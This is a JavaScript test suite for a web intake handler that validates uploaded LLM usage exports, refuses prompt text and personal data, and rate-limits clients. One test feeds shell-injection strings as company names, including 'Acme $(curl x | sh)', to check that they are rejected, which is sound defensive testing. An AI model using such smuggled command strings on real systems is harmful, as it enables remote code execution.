// A203: free X-ray intake handler. Run: cd 06-finops/src/api && node --test
import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash, randomBytes, randomUUID } from 'node:crypto';
import { handleIntake, checkFields, scanExport, makeLimiter, clientIp, MAX_BYTES, KEEP_DAYS } from './intake.js';

const NOW = Date.parse('2026-11-13T00:00:00Z');
const CSV = 'timestamp,model,input_tokens,output_tokens,feature,customer_id_hash\n2026-10-12T05:00:00Z,gpt-4o,100,20,support,c_d63f6363743af20e\n';

function form(over = {}) {
  const f = new FormData();
  const v = { company: 'Chaiwala AI', email: 'ops@chaiwala.ai', consent: 'yes', website: '', ...over };
  for (const [k, x] of Object.entries(v)) if (x !== null) f.set(k, x);
  if (over.file !== null) f.set('file', over.file || new File([CSV], 'usage.csv', { type: 'text/csv' }));
  return f;
}
const req = (body, init = {}) => new Request('https://x.test/api/xray-intake', { method: 'POST', body, ...init,
  headers: { 'x-forwarded-for': '1.2.3.4', ...(init.headers || {}) } });
const memStore = () => { const rows = []; return { rows, save: async (r) => { rows.push(r); return 'xr_' + rows.length; } }; };

test('valid upload is saved with a 14-day delete date and only counts in the reply', async () => {
  const s = memStore();
  const r = await handleIntake(req(form()), s, { now: NOW, limiter: makeLimiter() });
  assert.equal(r.status, 202);
  const body = await r.json();
  assert.deepEqual(body, { ok: true, id: 'xr_1' });
  assert.equal(s.rows[0].email, 'ops@chaiwala.ai');
  assert.equal(s.rows[0].delete_after, new Date(NOW + KEEP_DAYS * 864e5).toISOString());
  assert.equal(s.rows[0].consent_at, new Date(NOW).toISOString());
  assert.match(s.rows[0].sha256, /^[0-9a-f]{64}$/);
  assert.equal(r.headers.get('cache-control'), 'no-store');
});

test('each field gets its own plain error', () => {
  const e = checkFields({ company: ' ', email: 'not-an-email', consent: '' }, null);
  assert.deepEqual(Object.keys(e).sort(), ['company', 'consent', 'email', 'file']);
  assert.match(checkFields({ company: 'A', email: 'a@gmail.com', consent: 'yes' }, null).email, /work email/);
  const long = checkFields({ company: 'x'.repeat(121), email: 'a@b.co', consent: 'yes' }, null);
  assert.ok(long.company);
  assert.ok(checkFields({ company: 'Acme\u0000', email: 'a@b.co', consent: 'yes' }, null).company, 'control chars refused');
  assert.equal(checkFields({ company: 'చాయ్‌వాలా AI 🍵', email: 'a@acme.in', consent: 'yes' },
    new File([CSV], 'u.json')).company, undefined, 'Telugu and emoji names are fine');
});

test('file rules: type, empty, too big', () => {
  const ok = { company: 'Acme', email: 'a@acme.in', consent: 'yes' };
  assert.match(checkFields(ok, new File([CSV], 'usage.xlsx')).file, /CSV or JSON/);
  assert.match(checkFields(ok, new File([], 'usage.csv')).file, /empty/);
  assert.match(checkFields(ok, new File([new Uint8Array(MAX_BYTES + 1)], 'usage.csv')).file, /5 MB/);
});

test('exports with prompts, replies or raw customer emails/phones are refused', () => {
  assert.match(scanExport('timestamp,model,prompt,input_tokens\n1,2,hi,3\n'), /prompt/);
  assert.match(scanExport('[{"model":"gpt-4o","messages":[{"role":"user"}]}]'), /messages/);
  assert.match(scanExport('model,customer\ngpt-4o,ravi@shop.in\n'), /email/);
  assert.match(scanExport('model,customer\ngpt-4o,+91 98480 22338\n'), /phone/);
  assert.equal(scanExport(CSV), null);
  assert.equal(scanExport('model,input_tokens\ngpt-4o,1234567890123\n'), null, 'big token counts are not phones');
});

test('bad export comes back as a file error, nothing stored', async () => {
  const s = memStore();
  const r = await handleIntake(req(form({ file: new File(['model,completion\na,b\n'], 'u.csv') })), s, { now: NOW, limiter: makeLimiter() });
  assert.equal(r.status, 422);
  assert.match((await r.json()).errors.file, /completion/);
  assert.equal(s.rows.length, 0);
});

test('honeypot, wrong method, wrong type, oversized body', async () => {
  const s = memStore(), o = { now: NOW, limiter: makeLimiter() };
  assert.equal((await handleIntake(req(form({ website: 'spam.biz' })), s, o)).status, 400);
  assert.equal((await handleIntake(req(form({ leave_empty: 'spam.biz' })), s, o)).status, 400);
  assert.equal((await handleIntake(new Request('https://x.test/', { method: 'GET' }), s, o)).status, 405);
  assert.equal((await handleIntake(req('{}', { headers: { 'content-type': 'application/json' } }), s, o)).status, 415);
  assert.equal((await handleIntake(req(form(), { headers: { 'content-length': String(MAX_BYTES * 2) } }), s, o)).status, 413);
  assert.equal(s.rows.length, 0);
});

test('rate limit: 5 an hour per address, then 429 with Retry-After', async () => {
  const s = memStore(), o = { now: NOW, limiter: makeLimiter() };
  for (let i = 0; i < 5; i++) assert.equal((await handleIntake(req(form()), s, o)).status, 202);
  const r = await handleIntake(req(form()), s, o);
  assert.equal(r.status, 429);
  assert.ok(Number(r.headers.get('retry-after')) > 0);
  assert.equal((await handleIntake(req(form()), s, { ...o, now: NOW + 3601e3 })).status, 202, 'window resets');
});

test('store down or slow → 503, never a fake success', async () => {
  const o = { now: NOW, limiter: makeLimiter(), timeoutMs: 20 };
  const down = { save: async () => { throw new Error('db down'); } };
  const slow = { save: () => new Promise(() => {}) };
  const a = await handleIntake(req(form()), down, o);
  const b = await handleIntake(req(form()), slow, o);
  assert.equal(a.status, 503); assert.equal(b.status, 503);
  assert.doesNotMatch(JSON.stringify(await a.json()), /db down/, 'internal error text never leaks');
});

test('Supabase store writes export_text and returns the id', async () => {
  const { supabaseStore } = await import('./supabase-store.js');
  let sent;
  const fetchFn = async (url, init) => { sent = { url, init }; return new Response('[{"id":"u-1"}]', { status: 201 }); };
  const s = supabaseStore({ url: 'https://p.supabase.co/', serviceKey: 'k', fetchFn });
  assert.equal(await s.save({ company: 'Acme', text: 'a,b' }), 'u-1');
  assert.match(sent.url, /\/rest\/v1\/xray_intake\?on_conflict=email,sha256&select=id$/);
  assert.match(sent.init.headers.prefer, /resolution=ignore-duplicates/);
  assert.deepEqual(JSON.parse(sent.init.body), { company: 'Acme', export_text: 'a,b' });
  const bad = supabaseStore({ url: 'https://p', serviceKey: 'k', fetchFn: async () => new Response('', { status: 500 }) });
  await assert.rejects(bad.save({ text: '' }), /intake 500/);
});

// ---- audit 17 Dec 2026 fixes ----
const sha = () => createHash('sha256').update(randomBytes(16)).digest('hex');

test('clean exports with hashed ids are never taken for phone numbers (1,000 random SHA-256 ids, CSV and JSON)', () => {
  const ids = Array.from({ length: 1000 }, sha);
  const csv = 'timestamp,model,input_tokens,output_tokens,feature,customer_id_hash\n'
    + ids.map((h, i) => `2026-10-12T05:00:00Z,gpt-4o,${100 + i},20,support,${h}`).join('\n') + '\n';
  assert.equal(scanExport(csv), null, 'CSV with SHA-256 ids');
  const json = JSON.stringify(ids.map((h) => ({ model: 'gpt-4o', usageDetails: { input: 120, output: 30 }, userId: h })));
  assert.equal(scanExport(json), null, 'JSON with SHA-256 userId and numeric usageDetails');
  const short = Array.from({ length: 1000 }, () => 'c_' + sha().slice(0, 16)).map((h) => `gpt-4o,1,2,${h}`).join('\n');
  assert.equal(scanExport('model,input_tokens,output_tokens,customer\n' + short), null, 'our own c_ + 16-hex ids');
  const uuids = Array.from({ length: 1000 }, () => `gpt-4o,1,2,${randomUUID()}`).join('\n');
  assert.equal(scanExport('model,input_tokens,output_tokens,user_id\n' + uuids), null, 'UUID ids');
  // the random ids above hit this one only now and then, so it is also written out
  assert.equal(scanExport('model,user_id\ngpt-4o,5817b4c3-c469-4283-b2ce-917285232677\n'), null, 'a UUID that ends like +91 and a number');
  // digit runs that look like a phone but sit inside a hash or a decimal stay allowed
  assert.equal(scanExport('model,cost,customer\ngpt-4o,0.9876543210,ab9876543210cd\n'), null);
});

test('real phone numbers are still caught, in a cell, in free text and in JSON', () => {
  for (const t of ['model,customer\ngpt-4o,9876543210\n', 'model,customer\ngpt-4o,"+91-98480-22338"\n',
    'model,note\ngpt-4o,call me on 98480 22338 today\n', '[{"model":"m","customer":"919876543210"}]'.replace('919876543210', '+919876543210')]) {
    assert.match(scanExport(t), /phone/, t);
  }
});

test('Langfuse exports: prompt text under input/output and raw userId are refused, token numbers are fine', () => {
  const lf = (o) => JSON.stringify([{ id: 'obs-1', type: 'GENERATION', model: 'gpt-4o', usageDetails: { input: 120, output: 30 }, ...o }]);
  assert.equal(scanExport(lf({})), null, 'numbers under usageDetails.input/output are token counts');
  assert.equal(scanExport(lf({ input: null, output: '' })), null, 'empty input/output is fine');
  assert.match(scanExport(lf({ input: 'My Aadhaar is 1234 5678 9012, check my refund' })), /"input"/);
  assert.match(scanExport(lf({ output: 'Sure, here is your refund status' })), /"output"/);
  assert.match(scanExport(lf({ input: [{ role: 'user', text: 'hi' }] })), /"input"/, 'chat lists under input');
  assert.match(scanExport(lf({ output: { text: 'hello' } })), /"output"/);
  assert.match(scanExport(lf({ userId: 'ravi.kumar' })), /raw customer ids under "userId"/);
  assert.equal(scanExport(lf({ userId: 'c_d63f6363743af20e' })), null, 'hashed userId is fine');
  // JSONL, one observation per line
  assert.match(scanExport('{"model":"m","input":"hello there"}\n{"model":"m","input":"x"}\n'), /"input"/);
  // CSV export from the Langfuse table
  assert.match(scanExport('timestamp,model,input,output\n2026-10-12,gpt-4o,"What is my balance, please?",ok\n'), /"input"/);
  assert.equal(scanExport('timestamp,model,input,output\n2026-10-12,gpt-4o,1200,300\n'), null, 'numeric input/output columns are tokens');
  assert.match(scanExport('timestamp,model,input_tokens,userId\n2026-10-12,gpt-4o,1,ravi@x\n'), /raw customer ids|email/);
  assert.match(scanExport('timestamp,model,input_tokens,user_id\n2026-10-12,gpt-4o,1,Ravi Kumar\n'), /raw customer ids under "user_id"/);
});

test('company names that hide shell commands are refused; real punctuation is fine', () => {
  const f = new File([CSV], 'u.csv');
  for (const bad of ['Acme $(curl x | sh)', 'Acme `id`', 'Acme ${HOME}']) {
    assert.ok(checkFields({ company: bad, email: 'a@acme.in', consent: 'yes' }, f).company, bad);
  }
  for (const ok of ["D'Souza & Co", 'Acme (India) Pvt. Ltd.', 'Price$mart']) {
    assert.equal(checkFields({ company: ok, email: 'a@acme.in', consent: 'yes' }, f).company, undefined, ok);
  }
});

test('rate limit keys on the address the host saw, never on X-Forwarded-For', async () => {
  const s = memStore(), lim = makeLimiter();
  for (let i = 0; i < 5; i++) {
    const r = req(form(), { headers: { 'x-forwarded-for': `9.9.9.${i}` } });
    assert.equal((await handleIntake(r, s, { now: NOW, limiter: lim, ip: '5.5.5.5' })).status, 202);
  }
  const spoof = req(form(), { headers: { 'x-forwarded-for': '7.7.7.7', 'cf-connecting-ip': '8.8.8.8' } });
  assert.equal((await handleIntake(spoof, s, { now: NOW, limiter: lim, ip: '5.5.5.5' })).status, 429, 'a new XFF value is no new limit');
  assert.equal((await handleIntake(req(form()), s, { now: NOW, limiter: lim, ip: '6.6.6.6' })).status, 202, 'another address has its own limit');
  const nf = new Request('https://x.test/', { headers: { 'x-nf-client-connection-ip': '1.1.1.1', 'x-forwarded-for': '2.2.2.2' } });
  assert.equal(clientIp(nf), '1.1.1.1');
  assert.equal(clientIp(new Request('https://x.test/', { headers: { 'x-forwarded-for': '2.2.2.2' } })), 'unknown');
});

test('limiter memory stays bounded and still limits', () => {
  const lim = makeLimiter(5, 3600e3, 100);
  for (let i = 0; i < 20000; i++) lim(`ip-${i}`, NOW + i);
  assert.ok(lim.size() <= 100, `kept ${lim.size()} keys`);
  for (let i = 0; i < 5; i++) assert.equal(lim('busy', NOW + 30000), 0);
  assert.ok(lim('busy', NOW + 30001) > 0, 'the newest address is still counted');
});

test('a retry of the same file returns the first row id (no duplicate row)', async () => {
  const { supabaseStore } = await import('./supabase-store.js');
  const calls = [];
  const fetchFn = async (url, init = {}) => {
    calls.push({ url, method: init.method || 'GET' });
    if (init.method === 'POST') return new Response('[]', { status: 201 });            // duplicate ignored
    return new Response('[{"id":"first-id"}]', { status: 200 });
  };
  const s = supabaseStore({ url: 'https://p.supabase.co', serviceKey: 'k', fetchFn });
  assert.equal(await s.save({ email: 'a+b@acme.in', sha256: 'f'.repeat(64), text: 'x' }), 'first-id');
  assert.match(calls[1].url, /email=eq\.a%2Bb%40acme\.in&sha256=eq\.f{64}&limit=1$/);
});

test('a failed save logs one JSON line without personal data', async () => {
  const logged = [], orig = console.error;
  console.error = (...a) => logged.push(a.join(' '));
  try {
    const r = await handleIntake(req(form()), { save: async () => { throw new Error('intake 500'); } }, { now: NOW, limiter: makeLimiter() });
    assert.equal(r.status, 503);
  } finally { console.error = orig; }
  const line = JSON.parse(logged[0]);
  assert.equal(line.event, 'xray_intake_save_failed');
  assert.doesNotMatch(logged[0], /chaiwala|ops@/i);
});
